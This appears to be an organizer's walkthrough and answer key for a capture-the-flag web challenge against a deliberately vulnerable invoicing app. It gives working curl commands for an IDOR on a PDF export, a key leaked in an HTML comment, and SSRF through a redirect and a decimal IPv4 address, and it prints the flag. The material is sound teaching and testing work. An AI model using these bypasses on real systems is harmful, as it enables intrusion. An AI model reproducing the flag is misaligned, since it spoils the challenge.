# Organizer Walkthrough — Receipts Please

## Intended chain

1. Sign in as the starter demo account (`demo@invoicehub.test` / `receipt123`).
2. Enumerate sequential invoice IDs. `GET /api/invoices/1002` correctly enforces ownership and returns 404, but `GET /api/invoices/1002/pdf` omits the owner check.
3. The PDF-like export reveals the shared invoice token `/shared/share-northstar-1002`.
4. The shared invoice page includes a legacy integration key in an HTML comment: `ih_live_business_7c91d2e8f0a44b6b`.
5. Submit a receipt import with `X-API-Key` set to that key.
6. Reach the private vault through SSRF. Two intended bypasses are available:
   - **Redirect bypass:** use the app's `/vendor/receipt-redirect?next=...` endpoint as the initial URL. The importer validates only the first URL, then `requests` follows the redirect to the internal destination.
   - **Alternate IPv4 representation:** the vault is pinned to `172.28.0.10`; its 32-bit decimal form is `2887516170`. The hostname-only textual blocklist does not canonicalize alternate IPv4 notation.
7. The vault returns `OXCODE{RECEIPTS_PLEASE_INTERNAL_ARCHIVE}` from `/flag`.

## Example requests (local organizer stack)

```bash
# Login and test the secured JSON route
curl -i -c cookies.txt -d 'email=demo@invoicehub.test&password=receipt123' http://localhost:5000/login
curl -i -b cookies.txt http://localhost:5000/api/invoices/1002

# Broken export route reveals the shared invoice token
curl -i -b cookies.txt http://localhost:5000/api/invoices/1002/pdf

# Shared page leaks the integration key in an HTML comment
curl -s http://localhost:5000/shared/share-northstar-1002

# Direct decimal IPv4 bypass
curl -s -X POST http://localhost:5000/api/receipts/import \
  -H 'Content-Type: application/json' \
  -H 'X-API-Key: ih_live_business_7c91d2e8f0a44b6b' \
  -d '{"url":"http://2887516170:9000/flag"}'

# Redirect bypass; the redirect endpoint itself is on InvoiceHub
curl -s -X POST http://localhost:5000/api/receipts/import \
  -H 'Content-Type: application/json' \
  -H 'X-API-Key: ih_live_business_7c91d2e8f0a44b6b' \
  -d '{"url":"http://invoicehub:5000/vendor/receipt-redirect?next=http%3A%2F%2F172.28.0.10%3A9000%2Fflag"}'
```

## Decoys

- `OXCODE{NOT_THE_REAL_RECEIPT}` is printed in the invoice footer.
- `/admin` is intentionally not implemented; it returns the normal 404.

## Security boundary

This challenge is intentionally vulnerable. Run only in an isolated Docker network. Do not attach production credentials, host mounts, Docker socket access, or sensitive services. The vault must not publish port 9000 to the host or public internet.
